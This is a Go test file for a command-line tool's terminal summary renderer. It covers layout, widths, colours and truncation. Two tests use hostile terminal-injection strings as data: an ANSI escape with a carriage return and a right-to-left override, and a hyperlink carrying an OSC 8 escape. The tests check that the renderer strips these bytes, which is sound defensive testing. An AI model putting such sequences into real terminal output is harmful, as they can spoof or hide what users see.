package summary

import (
	"flag"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"

	"github.com/intentdriven/abcd/internal/term"
	"github.com/intentdriven/abcd/internal/textwidth"
)

// csiRE matches one CSI sequence, the only escapes the renderer composes.
var csiRE = regexp.MustCompile("\x1b\\[[0-9;]*m")

// csi is l with every escape the renderer composed taken out.
func csi(l string) string { return csiRE.ReplaceAllString(l, "") }

var update = flag.Bool("update", false, "rewrite the golden renders under testdata")

// golden compares lines with testdata/<name>.golden, or rewrites it under
// -update. An escape byte is written as \e, so a colour golden reads as text.
func golden(t *testing.T, name string, lines []string) {
	t.Helper()
	p := filepath.Join("testdata", name+".golden")
	got := strings.ReplaceAll(strings.Join(lines, "\n")+"\n", "\x1b", `\e`)
	if *update {
		if err := os.WriteFile(p, []byte(got), 0o644); err != nil {
			t.Fatal(err)
		}
		return
	}
	want, err := os.ReadFile(p)
	if err != nil {
		t.Fatalf("%v (run with -update to write it)", err)
	}
	if got != string(want) {
		t.Errorf("%s differs from its golden:\n--- got\n%s--- want\n%s", name, got, want)
	}
}

// same fails unless got is want, line for line.
func same(t *testing.T, what string, got, want []string) {
	t.Helper()
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Errorf("%s:\n--- got\n%s\n--- want\n%s", what, strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

// chosen is the drain dry run's chosen layout (Design labs, Drain dry-run, R3)
// as a model, each headline's share on its own grey line beneath it.
func chosen() Model {
	return Model{
		Title: Title{Name: "abcd drain", Mode: "dry run"},
		Headlines: []Headline{
			{Mark: MarkPositive, Label: "Can fix", Count: 971, Sub: Share(971, 1620) + " of open issues"},
			{Mark: MarkNegative, Label: "Cannot fix", Count: 649, Sub: Share(649, 1620) + " of open issues", Groups: []Group{
				{Label: "Notes and ideas", Count: 332, Sub: "abcd capture promote <id>"},
				{Label: "Planned · serious", Count: 232, Sub: "abcd build <id>"},
				{Label: "Waiting on a ruling", Count: 55, Sub: `abcd decide "<ruling>"`},
				{Label: "Needs a decision", Count: 24, Sub: `abcd decide --adr "<title>"`},
				{Label: "Not ready yet", Count: 6, Sub: "abcd capture remedy <id>"},
			}},
		},
		Run: Run{Command: "abcd drain --drive"},
	}
}

// chosenLines is chosen() drawn at 52 columns with no colour.
var chosenLines = []string{
	"",
	"  abcd drain dry run",
	"",
	"  ✓ Can fix     971",
	"    60% of open issues",
	"  ✗ Cannot fix  649",
	"    40% of open issues",
	"     ├─ Notes and ideas        332",
	"     │  abcd capture promote <id>",
	"     ├─ Planned · serious      232",
	"     │  abcd build <id>",
	"     ├─ Waiting on a ruling     55",
	`     │  abcd decide "<ruling>"`,
	"     ├─ Needs a decision        24",
	`     │  abcd decide --adr "<title>"`,
	"     └─ Not ready yet            6",
	"        abcd capture remedy <id>",
	"",
	"  Run abcd drain --drive",
}

// TestChosenLayoutPlain: at 52 columns with no colour the render is the chosen
// layout under its title block, each share on a grey line of its own.
func TestChosenLayoutPlain(t *testing.T) {
	got := Render(chosen(), Frame{Width: 52, Mode: term.Mono})
	same(t, "the plain render is not the chosen layout", got, chosenLines)
	golden(t, "chosen-52-plain", got)
}

// TestChosenLayoutColour: the same text, painted by role: title bold and mode
// dim, can fix green, cannot fix yellow, counts bold, sub-lines and tree
// dim, the run command cyan; every colour rung paints the same named colours.
func TestChosenLayoutColour(t *testing.T) {
	got := Render(chosen(), Frame{Width: 52, Mode: term.Ansi16})
	golden(t, "chosen-52-colour", got)
	for i, l := range got {
		if stripped := csi(l); stripped != chosenLines[i] {
			t.Errorf("line %d with its escapes taken out is %q, want the plain %q", i, stripped, chosenLines[i])
		}
	}
	text := strings.Join(got, "\n")
	for _, want := range []string{"\x1b[32m✓ Can fix\x1b[0m", "\x1b[33m✗ Cannot fix\x1b[0m", "\x1b[1m971\x1b[0m",
		"    \x1b[2m60% of open issues\x1b[0m", "\x1b[2m     │\x1b[0m  \x1b[2mabcd build <id>\x1b[0m",
		"\x1b[1mRun\x1b[0m \x1b[36mabcd drain --drive\x1b[0m", "\x1b[1mabcd drain\x1b[0m \x1b[2mdry run\x1b[0m"} {
		if !strings.Contains(text, want) {
			t.Errorf("the colour render lacks %q", want)
		}
	}
	for _, m := range []term.ColorMode{term.Ansi256, term.TrueColor} {
		if strings.Join(Render(chosen(), Frame{Width: 52, Mode: m}), "\n") != text {
			t.Errorf("mode %d paints differently from the sixteen named colours", m)
		}
	}
}

// TestChosenLayoutASCII: without a UTF-8 locale the marks, tree glyphs and
// middle dot fall back to ASCII, in the same columns.
func TestChosenLayoutASCII(t *testing.T) {
	got := Render(chosen(), Frame{Width: 52, Mode: term.Mono, ASCII: true})
	golden(t, "chosen-52-ascii", got)
	for _, l := range got {
		for _, r := range l {
			if r > 0x7e {
				t.Fatalf("an ASCII render carries %q in %q", r, l)
			}
		}
	}
	for i := range got {
		if textwidth.Columns(got[i]) != textwidth.Columns(chosenLines[i]) {
			t.Errorf("line %d is %d columns in ASCII and %d in UTF-8", i, textwidth.Columns(got[i]), textwidth.Columns(chosenLines[i]))
		}
	}
	if got[3] != "  + Can fix     971" || got[7] != "     |- Notes and ideas        332" || got[16] != "        abcd capture remedy <id>" || got[15] != "     `- Not ready yet            6" {
		t.Errorf("the ASCII glyphs:\n%s", strings.Join(got, "\n"))
	}
}

// longLabel is chosen() with a label too long for any width the summary draws.
func longLabel() Model {
	m := chosen()
	m.Headlines[1].Groups[0].Label = "Notes, ideas, observations and process remarks nobody asked for at all"
	return m
}

// TestNarrowWindowTruncatesNeverWraps: at 40 columns a label too long for the
// window is cut with an ellipsis, a context sub-line too, no line but a
// command is wider than the window, and the line count is the same as at 52.
// A command sub-line too long for the window is drawn whole: cut, it would
// not run.
func TestNarrowWindowTruncatesNeverWraps(t *testing.T) {
	const command = `abcd decide --adr "<a title long enough to run past the window>"`
	m := longLabel()
	m.Warnings = []Warning{{Text: "This copy lacks release v0.19.0", Sub: "git fetch --tags"}}
	m.Headlines[1].Groups[3].Sub = command
	m.Headlines[0].Sub = "a context line long enough to run past the window"
	got := Render(m, Frame{Width: 40, Mode: term.Mono})
	golden(t, "narrow-40-plain", got)
	whole := false
	for _, l := range got {
		if strings.HasSuffix(l, command) {
			whole = true
			continue
		}
		if textwidth.Columns(l) > 40 {
			t.Errorf("a line wider than 40 columns: %q", l)
		}
	}
	if !whole {
		t.Errorf("the long command was cut:\n%s", strings.Join(got, "\n"))
	}
	if !strings.Contains(strings.Join(got, "\n"), "…") {
		t.Errorf("nothing was cut with an ellipsis:\n%s", strings.Join(got, "\n"))
	}
	if len(got) != len(Render(m, Frame{Width: 52, Mode: term.Mono})) {
		t.Errorf("the narrow render has a different number of lines, so something wrapped")
	}
	for _, l := range Render(m, Frame{Width: 40, Mode: term.Ansi16}) {
		if textwidth.Columns(csi(l)) > 40 && !strings.Contains(l, command) {
			t.Errorf("a painted line wider than 40 columns: %q", l)
		}
	}
}

// TestUnknownWidthIs52: a width of zero or less renders at the cap, 52.
func TestUnknownWidthIs52(t *testing.T) {
	same(t, "an unknown width", Render(longLabel(), Frame{}), Render(longLabel(), Frame{Width: 52}))
}

// TestCappedAt52: whatever the window's width, no line is wider than 52
// columns; a wide window draws what 52 does.
func TestCappedAt52(t *testing.T) {
	wide := Render(longLabel(), Frame{Width: 200, Mode: term.Mono})
	same(t, "a 200-column window", wide, Render(longLabel(), Frame{Width: 52, Mode: term.Mono}))
	golden(t, "capped-200-plain", wide)
	for _, l := range wide {
		if textwidth.Columns(l) > 52 {
			t.Errorf("a line wider than 52 columns: %q", l)
		}
	}
}

// TestShareRounding: a share is rounded to a whole percent, never claiming
// none or all of a total it is not.
func TestShareRounding(t *testing.T) {
	for _, c := range []struct {
		count, total int
		want         string
	}{
		{0, 1620, "0%"}, {1, 1620, "<1%"}, {8, 1620, "<1%"}, {9, 1620, "1%"},
		{971, 1620, "60%"}, {649, 1620, "40%"}, {1, 2, "50%"}, {1, 3, "33%"}, {2, 3, "67%"},
		{1619, 1620, ">99%"}, {1620, 1620, "100%"}, {5, 0, ""},
	} {
		if got := Share(c.count, c.total); got != c.want {
			t.Errorf("Share(%d, %d) = %q, want %q", c.count, c.total, got, c.want)
		}
	}
}

// TestCountGroupsThousands: every count is grouped by thousands.
func TestCountGroupsThousands(t *testing.T) {
	for n, want := range map[int]string{0: "0", 7: "7", 971: "971", 1000: "1,000", 16378: "16,378", 1234567: "1,234,567", -4321: "-4,321"} {
		if got := Count(n); got != want {
			t.Errorf("Count(%d) = %q, want %q", n, got, want)
		}
	}
}

// TestZeroHeadlineDrawsNoTree: a headline counting nothing shows the headline
// and its sub-line and no tree, and a group counting nothing is left out. The
// Run line's command stays whole though the table is narrower than it.
func TestZeroHeadlineDrawsNoTree(t *testing.T) {
	m := Model{
		Title: Title{Name: "abcd drain", Mode: "dry run"},
		Headlines: []Headline{
			{Mark: MarkPositive, Label: "Can fix", Count: 12, Sub: Share(12, 12) + " of open issues", Groups: []Group{{Label: "Nothing", Count: 0, Sub: "abcd x"}}},
			{Mark: MarkNegative, Label: "Cannot fix", Count: 0, Sub: Share(0, 12) + " of open issues", Groups: []Group{{Label: "Notes", Count: 0, Sub: "abcd y"}}},
		},
		Run: Run{Command: "abcd drain --drive"},
	}
	got := Render(m, Frame{Width: 52, Mode: term.Mono})
	golden(t, "zero-52-plain", got)
	same(t, "a zero headline", got, []string{
		"", "  abcd drain dry run", "",
		"  ✓ Can fix     12", "    100% of open issues",
		"  ✗ Cannot fix   0", "    0% of open issues",
		"", "  Run abcd drain --drive",
	})
}

// TestWarningsBlock: the warnings sit between the title block and the
// headlines, each a "!" and a few words in the warning role, with its
// sub-line in grey under the text when it has one, then an empty line.
func TestWarningsBlock(t *testing.T) {
	m := chosen()
	m.Warnings = []Warning{
		{Text: "This copy lacks release v0.19.0", Sub: "git fetch --tags"},
		{Text: "Merged judged from git (public)"},
	}
	plain := Render(m, Frame{Width: 52, Mode: term.Mono})
	golden(t, "warnings-52-plain", plain)
	same(t, "the warnings block", plain[:8], []string{"", "  abcd drain dry run", "", "  ! This copy lacks release v0.19.0", "    git fetch --tags",
		"  ! Merged judged from git (public)", "", "  ✓ Can fix     971"})
	colour := Render(m, Frame{Width: 52, Mode: term.Ansi16})
	golden(t, "warnings-52-colour", colour)
	text := strings.Join(colour, "\n")
	for _, w := range []string{"  \x1b[1;33m!\x1b[0m \x1b[33mThis copy lacks release v0.19.0\x1b[0m", "\n    \x1b[2mgit fetch --tags\x1b[0m\n"} {
		if !strings.Contains(text, w) {
			t.Errorf("the colour warnings lack %q:\n%q", w, text)
		}
	}
	if ascii := Render(m, Frame{Width: 52, Mode: term.Mono, ASCII: true}); ascii[3] != "  ! This copy lacks release v0.19.0" {
		t.Errorf("the ASCII warning mark is not !: %q", ascii[3])
	}
}

// TestNoLineIsWiderThanTheTable: the Run line's sub-line is fitted within the
// width of the table under it (its widest headline, row or sub-line), even in
// a window wide enough to hold more. The warnings are drawn whole instead, so
// a narrow table never cuts one.
func TestNoLineIsWiderThanTheTable(t *testing.T) {
	m := chosen()
	m.Warnings = []Warning{
		{Text: "This copy lacks release v0.19.0, so every deferral past it reads as unknown", Sub: "git fetch --tags && abcd drain --dry-run"},
		{Text: "Merged judged from git (public)"},
	}
	m.Run.Sub = "details: abcd drain --list, or --show <kind>"
	got := Render(m, Frame{Width: 120, Mode: term.Mono})
	golden(t, "long-warning-120-plain", got)
	// The widest line of the table is `     │  abcd decide --adr "<title>"`.
	const table = 35
	for i, l := range got {
		if i >= 3 && i <= 5 {
			continue // the warnings, drawn whole
		}
		if textwidth.Columns(l) > table {
			t.Errorf("a line wider than the table's %d columns: %q", table, l)
		}
	}
	same(t, "the warnings drawn whole", got[3:6], []string{
		"  ! This copy lacks release v0.19.0, so every deferral past it reads as unknown",
		"    git fetch --tags && abcd drain --dry-run",
		"  ! Merged judged from git (public)",
	})
	same(t, "the Run line cut to the table", got[len(got)-2:], []string{"  Run abcd drain --drive", "      details: abcd drain --list,…"})
	for i, l := range Render(m, Frame{Width: 120, Mode: term.Ansi16}) {
		if csi(l) != got[i] {
			t.Errorf("line %d painted is %q, plain %q", i, csi(l), got[i])
		}
	}
	// With no table under them, the title and warnings are drawn whole too.
	bare := Render(Model{Title: Title{Name: "abcd drain", Mode: "notes and ideas"}, Warnings: m.Warnings[:1]}, Frame{Width: 120, Mode: term.Mono})
	same(t, "a warning with no table", bare, []string{"", "  abcd drain notes and ideas", "",
		"  ! This copy lacks release v0.19.0, so every deferral past it reads as unknown", "    git fetch --tags && abcd drain --dry-run", ""})
}

// TestFactLines: a fact is its count first and bold, then its noun, with its
// source on a grey line beneath; facts come before the headlines, an empty
// line between.
func TestFactLines(t *testing.T) {
	m := Model{
		Title: Title{Name: "abcd landings"},
		Facts: []Fact{
			{Count: 16378, Noun: "commits", Sub: "From git, conventions and abcd's record"},
			{Count: 412, Noun: "pull requests"},
		},
		Headlines: []Headline{{Mark: MarkPositive, Label: "Reviewed", Count: 398}, {Mark: MarkNegative, Label: "Unreviewed", Count: 14}},
	}
	got := Render(m, Frame{Width: 52, Mode: term.Mono})
	golden(t, "facts-52-plain", got)
	same(t, "the facts", got, []string{
		"", "  abcd landings", "",
		"  16,378 commits",
		"  From git, conventions and abcd's record",
		"  412 pull requests",
		"",
		"  ✓ Reviewed    398",
		"  ✗ Unreviewed   14",
	})
	colour := Render(m, Frame{Width: 52, Mode: term.Ansi16})
	golden(t, "facts-52-colour", colour)
	if colour[3] != "  \x1b[1m16,378\x1b[0m commits" || colour[4] != "  \x1b[2mFrom git, conventions and abcd's record\x1b[0m" {
		t.Errorf("the fact is not painted count first and bold, its source grey:\n%q\n%q", colour[3], colour[4])
	}
}

// TestSubLinesSitUnderTheirRow: a group's context and the Run line's detail
// go on their own grey line under the row, never beside it, with the tree's
// continuation carried down the left.
func TestSubLinesSitUnderTheirRow(t *testing.T) {
	m := Model{
		Headlines: []Headline{{Label: "Next cut", Count: 3, Sub: "fix · 2 records", Groups: []Group{
			{Label: "Fixes", Count: 2, Sub: "iss-1, iss-2"},
			{Label: "Additions", Count: 1},
		}}},
		Run: Run{Command: "abcd launch", Sub: "see: abcd log"},
	}
	got := Render(m, Frame{Width: 52, Mode: term.Mono})
	same(t, "the sub-lines", got, []string{
		"",
		"    Next cut  3",
		"    fix · 2 records",
		"     ├─ Fixes        2",
		"     │  iss-1, iss-2",
		"     └─ Additions    1",
		"",
		"  Run abcd launch",
		"      see: abcd log",
	})
}

// TestDataCannotWriteControlBytes: every string from the model passes
// termsafe, so a label, sub-line, fact or warning carrying an escape draws
// no escape in Mono, and only the renderer's own in colour.
func TestDataCannotWriteControlBytes(t *testing.T) {
	evil := "a\x1b[31mb\rc\u202ed"
	m := Model{
		Title:     Title{Name: evil, Mode: evil},
		Warnings:  []Warning{{Text: evil, Sub: evil}},
		Facts:     []Fact{{Count: 1, Noun: evil, Sub: evil}},
		Headlines: []Headline{{Mark: MarkNegative, Label: evil, Count: 2, Sub: evil, Groups: []Group{{Label: evil, Count: 2, Sub: evil}}}},
		Run:       Run{Command: evil, Sub: evil},
	}
	for _, l := range Render(m, Frame{Width: 52, Mode: term.Mono}) {
		if strings.ContainsAny(l, "\x1b\r\u202e") {
			t.Errorf("a control byte from the data reached the render: %q", l)
		}
	}
	for _, l := range Render(m, Frame{Width: 52, Mode: term.Ansi16}) {
		if strings.ContainsAny(csi(l), "\x1b\r\u202e") {
			t.Errorf("a control byte from the data reached the colour render: %q", l)
		}
	}
}

// marked is the disembark probe's fact block (Design labs, CLI output,
// disembark-probe): one fact marked, so every fact is drawn with a mark column
// and the counts right-aligned.
func marked() Model {
	return Model{
		Title: Title{Name: "abcd disembark", Mode: "probe"},
		Facts: []Fact{
			{Mark: MarkPositive, Count: 24, Noun: "sections grounded (100%)"},
			{Count: 0, Noun: "partial"},
			{Count: 0, Noun: "blank"},
			{Count: 16378, Noun: "commits", Sub: "From git, conventions and abcd's record"},
		},
		Run: Run{Command: "abcd disembark plan ."},
	}
}

// TestMarkedFacts: a fact block where one fact carries a mark draws a mark
// column, the counts right-aligned in one column, each noun two spaces after
// it and each sub-line under its noun; the mark alone is painted, and a
// danger or warning mark takes its own role. At 40 columns a noun is cut,
// never wrapped.
func TestMarkedFacts(t *testing.T) {
	same(t, "the marked facts", Render(marked(), Frame{Width: 52, Mode: term.Mono}), []string{
		"", "  abcd disembark probe", "",
		"  ✓     24  sections grounded (100%)",
		"         0  partial",
		"         0  blank",
		"    16,378  commits",
		"            From git, conventions and abcd's record",
		"",
		"  Run abcd disembark plan .",
	})
	narrow := Render(marked(), Frame{Width: 40, Mode: term.Mono})
	same(t, "the marked facts at 40", narrow, []string{
		"", "  abcd disembark probe", "",
		"  ✓     24  sections grounded (100%)",
		"         0  partial",
		"         0  blank",
		"    16,378  commits",
		"            From git, conventions and a…",
		"",
		"  Run abcd disembark plan .",
	})
	colour := Render(marked(), Frame{Width: 52, Mode: term.Ansi16})
	if colour[3] != "  \x1b[32m✓\x1b[0m     \x1b[1m24\x1b[0m  sections grounded (100%)" || colour[6] != "    \x1b[1m16,378\x1b[0m  commits" {
		t.Errorf("the marked facts are not painted mark and count only:\n%q\n%q", colour[3], colour[6])
	}
	m := marked()
	m.Facts[0].Mark, m.Facts[1].Mark = MarkDanger, MarkWarning
	colour = Render(m, Frame{Width: 52, Mode: term.Ansi16})
	if !strings.HasPrefix(colour[3], "  \x1b[31m✗\x1b[0m ") || !strings.HasPrefix(colour[4], "  \x1b[33m!\x1b[0m ") {
		t.Errorf("a danger mark is not red or a warning mark not yellow:\n%q\n%q", colour[3], colour[4])
	}
	ascii := Render(m, Frame{Width: 52, Mode: term.Mono, ASCII: true})
	if ascii[3] != "  x     24  sections grounded (100%)" || ascii[4] != "  !      0  partial" {
		t.Errorf("the ASCII marks:\n%s", strings.Join(ascii, "\n"))
	}
	// A block with no mark keeps the plain count-first lines.
	if got := Render(Model{Facts: []Fact{{Count: 412, Noun: "pull requests"}}}, Frame{Width: 52, Mode: term.Mono}); got[1] != "  412 pull requests" {
		t.Errorf("an unmarked fact: %q", got[1])
	}
}

// TestDangerAndWarningHeadlines: a headline marked danger draws ✗ in red, one
// marked warning draws ! in yellow, each label painted with its mark; the
// trees under two headlines share one count column.
func TestDangerAndWarningHeadlines(t *testing.T) {
	m := Model{Headlines: []Headline{
		{Mark: MarkDanger, Label: "Errors", Count: 150, Groups: []Group{{Label: "Network addresses", Count: 150, Sub: "abcd lint --show addresses"}}},
		{Mark: MarkWarning, Label: "Warnings", Count: 42, Groups: []Group{{Label: "Host names", Count: 42}}},
	}}
	same(t, "the danger and warning headlines", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{"",
		"  ✗ Errors    150",
		"     └─ Network addresses    150",
		"        abcd lint --show addresses",
		"  ! Warnings   42",
		"     └─ Host names            42",
	})
	colour := Render(m, Frame{Width: 52, Mode: term.Ansi16})
	if colour[1] != "  \x1b[31m✗ Errors\x1b[0m    \x1b[1m150\x1b[0m" || colour[4] != "  \x1b[33m! Warnings\x1b[0m   \x1b[1m42\x1b[0m" {
		t.Errorf("the headlines' paint:\n%q\n%q", colour[1], colour[4])
	}
}

// TestVerbsTree: a bare group verb with no state of its own draws its
// sub-verbs as a tree at the margin, each label with its one command in grey
// beneath, under the facts and headlines when there are any; it counts
// nothing, so no row carries a number. A narrow window cuts a label, never a
// command.
func TestVerbsTree(t *testing.T) {
	m := Model{
		Title: Title{Name: "abcd embark"},
		Verbs: []Verb{
			{Label: "See what a lifeboat would write", Command: "abcd embark probe <lifeboat>"},
			{Label: "Unpack it", Command: "abcd embark from <lifeboat>"},
		},
		Run: Run{Command: "abcd embark probe <lifeboat>"},
	}
	same(t, "the verbs tree", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{
		"",
		"  abcd embark",
		"",
		"  ├─ See what a lifeboat would write",
		"  │  abcd embark probe <lifeboat>",
		"  └─ Unpack it",
		"     abcd embark from <lifeboat>",
		"",
		"  Run abcd embark probe <lifeboat>",
	})
	same(t, "the verbs tree in ASCII", Render(m, Frame{Width: 20, Mode: term.Mono, ASCII: true})[3:5], []string{
		"  |- See what a l...",
		"  |  abcd embark probe <lifeboat>",
	})
	colour := Render(m, Frame{Width: 52, Mode: term.Ansi16})
	if !strings.Contains(colour[4], term.Ansi16.Paint(term.RoleCommand, "abcd embark probe <lifeboat>")) {
		t.Errorf("the command is not painted grey: %q", colour[4])
	}
	m.Facts = []Fact{{Count: 3, Noun: "lifeboats"}}
	got := Render(m, Frame{Width: 52, Mode: term.Mono})
	same(t, "facts then verbs", got[3:6], []string{"  3 lifeboats", "", "  ├─ See what a lifeboat would write"})
}

// TestFactWithATree: a fact breaks into groups drawn as a tree under it and
// its sub-line, the list form's breakdown (Design labs, CLI output: capture,
// mentions, decide).
func TestFactWithATree(t *testing.T) {
	m := Model{
		Title: Title{Name: "abcd capture", Mode: "mentions"},
		Facts: []Fact{{Count: 27, Noun: "maybe fixed", Sub: "from 12,990 commits on main", Groups: []Group{
			{Label: "Named in code", Count: 13, Sub: "abcd capture mentions --code"},
			{Label: "Named in a record", Count: 14, Sub: "abcd capture mentions --record"},
		}}},
		Run: Run{Command: "abcd capture resolve <id>"},
	}
	same(t, "a fact with a tree", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{
		"", "  abcd capture mentions", "",
		"  27 maybe fixed",
		"  from 12,990 commits on main",
		"     ├─ Named in code            13",
		"     │  abcd capture mentions --code",
		"     └─ Named in a record        14",
		"        abcd capture mentions --record",
		"", "  Run abcd capture resolve <id>",
	})
}

// TestMarkedFactsDrawInColumns: when a fact carries a mark the facts are
// drawn as columns, the keys right-aligned (a word key among them), each
// sub-line under its noun, the facilitator board's layout.
func TestMarkedFactsDrawInColumns(t *testing.T) {
	m := Model{
		Title:    Title{Name: "abcd", Mode: "facilitator"},
		Warnings: []Warning{{Text: "1 review out of date", Sub: "abcd intent consistency"}},
		Facts: []Fact{
			{Mark: MarkActive, Count: 0, Noun: "building"},
			{Mark: MarkPositive, Count: 40, Noun: "ready to build", Sub: "next: Setting abcd up is short, plain, and finishes"},
			{Mark: MarkNegative, Count: 268, Noun: "parked"},
			{Count: 18, Noun: "model roles", Sub: "from the project's table"},
			{Value: "auto", Noun: "facilitator", Sub: "set by the project"},
		},
		Run: Run{Command: "abcd build itd-2610240823055889"},
	}
	want := []string{
		"", "  abcd facilitator", "",
		"  ! 1 review out of date", "    abcd intent consistency", "",
		"  ●    0  building",
		"  ✓   40  ready to build",
		"          next: Setting abcd up is short, plain,…",
		"  ✗  268  parked",
		"      18  model roles",
		"          from the project's table",
		"    auto  facilitator",
		"          set by the project",
		"", "  Run abcd build itd-2610240823055889",
	}
	m.Facts[1].Sub = "next: Setting abcd up is short, plain, and finishes well past the width"
	got := Render(m, Frame{Width: 52, Mode: term.Mono})
	want[8] = "          next: Setting abcd up is short, plain, an…"
	same(t, "the columns", got, want)
	colour := Render(m, Frame{Width: 52, Mode: term.Ansi16})
	for i, l := range colour {
		if csi(l) != got[i] {
			t.Errorf("line %d painted is %q, plain %q", i, csi(l), got[i])
		}
	}
	if colour[6] != "  \x1b[32m●\x1b[0m    \x1b[1m0\x1b[0m  building" || colour[12] != "    \x1b[1mauto\x1b[0m  facilitator" {
		t.Errorf("the columns are not painted mark, bold key, plain noun:\n%q\n%q", colour[6], colour[12])
	}
	if ascii := Render(m, Frame{Width: 52, Mode: term.Mono, ASCII: true}); ascii[6] != "  *    0  building" {
		t.Errorf("the ASCII in-progress mark: %q", ascii[6])
	}
}

// TestHeadlineShareSitsBesideItsCount: a headline's share is drawn in grey
// brackets beside its count, the count still right-aligned, and the trees
// under the headlines share one count column.
func TestHeadlineShareSitsBesideItsCount(t *testing.T) {
	m := Model{
		Title: Title{Name: "abcd intent"},
		Headlines: []Headline{
			{Mark: MarkPositive, Label: "Ready to build", Count: 40, Share: "13%"},
			{Mark: MarkNegative, Label: "Parked", Count: 268, Share: "87%", Groups: []Group{
				{Label: "Drafts, not yet planned", Count: 264, Sub: "abcd intent plan <id>"},
				{Label: "Planned, not yet ready", Count: 4, Sub: "abcd intent ready <id>"},
			}},
			{Mark: MarkPositive, Label: "Shipped", Count: 167, Groups: []Group{{Label: "Review owed", Count: 11, Sub: "abcd intent audit <id>"}}},
		},
		Run: Run{Command: "abcd build itd-2610240823055889"},
	}
	got := Render(m, Frame{Width: 52, Mode: term.Mono})
	same(t, "the shares", got, []string{
		"", "  abcd intent", "",
		"  ✓ Ready to build   40 (13%)",
		"  ✗ Parked          268 (87%)",
		"     ├─ Drafts, not yet planned    264",
		"     │  abcd intent plan <id>",
		"     └─ Planned, not yet ready       4",
		"        abcd intent ready <id>",
		"  ✓ Shipped         167",
		"     └─ Review owed                 11",
		"        abcd intent audit <id>",
		"", "  Run abcd build itd-2610240823055889",
	})
	if c := Render(m, Frame{Width: 52, Mode: term.Ansi16})[3]; c != "  \x1b[32m✓ Ready to build\x1b[0m   \x1b[1m40\x1b[0m \x1b[2m(13%)\x1b[0m" {
		t.Errorf("the share is not grey beside the count: %q", c)
	}
}

// TestBodyLinkIsAHyperlinkOnATerminal: a body line's link is an OSC 8
// hyperlink, underlined, when the frame draws links on a painted terminal; in
// a pipe, or on a mono terminal, the words stand alone with the URL whole on a
// grey line beneath, unless the line has a sub-line of its own. The text is
// cut at a word, and the Run line's command is drawn whole, never shortened,
// though it is wider than the body.
func TestBodyLinkIsAHyperlinkOnATerminal(t *testing.T) {
	const url = "https://github.com/o/r/blob/main/.abcd/work/issues/open/iss-2612040543305126-the-away-mode.md"
	const run = "  Run abcd capture promote iss-2612040543305126"
	m := Model{
		Title: Title{Name: "abcd", Mode: "iss-2612040543305126"},
		Body: []Line{
			{Text: "The stop check asks for a preflight that is already running and refuses"},
			{Text: "Open on GitHub ↗", Link: url},
			{},
			{Lead: "Open", Text: "minor", Sub: "not reserved"},
		},
		Run: Run{Command: "abcd capture promote iss-2612040543305126"},
	}
	piped := Render(m, Frame{Width: 46, Mode: term.Mono})
	same(t, "the piped record view", piped, []string{
		"", "  abcd iss-2612040543305126", "",
		"  The stop check asks for a preflight that is…",
		"  Open on GitHub ↗",
		"  " + url,
		"",
		"  Open · minor",
		"  not reserved",
		"", run,
	})
	same(t, "a mono terminal", Render(m, Frame{Width: 46, Mode: term.Mono, Links: true}), piped)
	tty := Render(m, Frame{Width: 46, Mode: term.Ansi16, Links: true})
	if want := "  \x1b]8;;" + url + "\x1b\\\x1b[4mOpen on GitHub ↗\x1b[0m\x1b]8;;\x1b\\"; tty[4] != want {
		t.Errorf("the link on a terminal:\n got %q\nwant %q", tty[4], want)
	}
	if tty[5] != "" || tty[6] != "  \x1b[1mOpen\x1b[0m · minor" || tty[7] != "  \x1b[2mnot reserved\x1b[0m" {
		t.Errorf("the state lines on a terminal:\n%q", tty[5:8])
	}
	for _, l := range tty {
		plain := csi(regexp.MustCompile("\x1b\\]8;;[^\x1b]*\x1b\\\\").ReplaceAllString(l, ""))
		if textwidth.Columns(plain) > 46 && plain != run {
			t.Errorf("a line wider than the window: %q", l)
		}
	}
	m.Body[1].Sub = "abcd iss-2612040543305126 --edit"
	m.Body[1].Text, m.Body[1].Link = "Open in editor ↗", "file:///tmp/x\x1b]8;;evil"
	if got := Render(m, Frame{Width: 52, Mode: term.Mono}); got[4] != "  Open in editor ↗" || got[5] != "  abcd iss-2612040543305126 --edit" {
		t.Errorf("a link with a sub-line of its own:\n%q", got[4:6])
	}
	for _, l := range Render(m, Frame{Width: 52, Mode: term.Ansi16, Links: true}) {
		if strings.Contains(l, "]8;;file") || strings.Contains(l, "evil") {
			t.Errorf("a link carrying a control byte was drawn as a hyperlink: %q", l)
		}
	}
}

// TestRowsWithAKindAndATail: a row's kind sits in a column of its own and its
// tail follows the text whole, the text cut at a word to make room; a tail too
// wide even alone takes the text's place and is cut itself.
func TestRowsWithAKindAndATail(t *testing.T) {
	m := Model{Rows: []Row{
		{ID: "iss-92", Kind: "major", Text: "onboarding-with-a-nonstandard-file-placement", Tail: "[uncommitted]"},
		{ID: "iss-7", Kind: "nitpick", Text: "short slug"},
		{ID: "iss-8", Kind: "minor", Text: "a slug", Tail: "[blocked-by iss-2612040543305126,iss-2612040543305127]", Sub: "the first line of its body, long enough to be cut at a word"},
	}}
	same(t, "rows with kinds and tails", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{
		"",
		"  iss-92  major    onboarding-with-a-… [uncommitted]",
		"  iss-7   nitpick  short slug",
		"  iss-8   minor    [blocked-by iss-2612040543305126…",
		"                   the first line of its body, long…",
	})
}

// TestRowsListOneRecordEach: rows put the ids in one column and each text
// cut at a word to the width, at 52 and at 40 columns.
func TestRowsListOneRecordEach(t *testing.T) {
	m := Model{
		Title: Title{Name: "abcd capture", Mode: "open · major"},
		Rows: []Row{
			{ID: "iss-92", Text: "Maintainer hunch: onboarding with a nonstandard file placement"},
			{ID: "iss-2608210932052003", Text: "abcd launches autonomous bug hunts for the user"},
		},
	}
	same(t, "rows at 52", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{
		"", "  abcd capture open · major", "",
		"  iss-92                Maintainer hunch…",
		"  iss-2608210932052003  abcd launches autonomous…",
	})
	same(t, "rows at 40", Render(m, Frame{Width: 40, Mode: term.Mono}), []string{
		"", "  abcd capture open · major", "",
		"  iss-92                Maintainer…",
		"  iss-2608210932052003  abcd launches…",
	})
}

// TestTitleAndWarningsStayWhole: on a narrow table in a 40-column window the
// title (its name and grey mode), each warning, a warning's grey line, a
// tree's command and the Run command are drawn whole, past the width if they
// must be; only a row label is cut, at a word with an ellipsis.
func TestTitleAndWarningsStayWhole(t *testing.T) {
	m := Model{
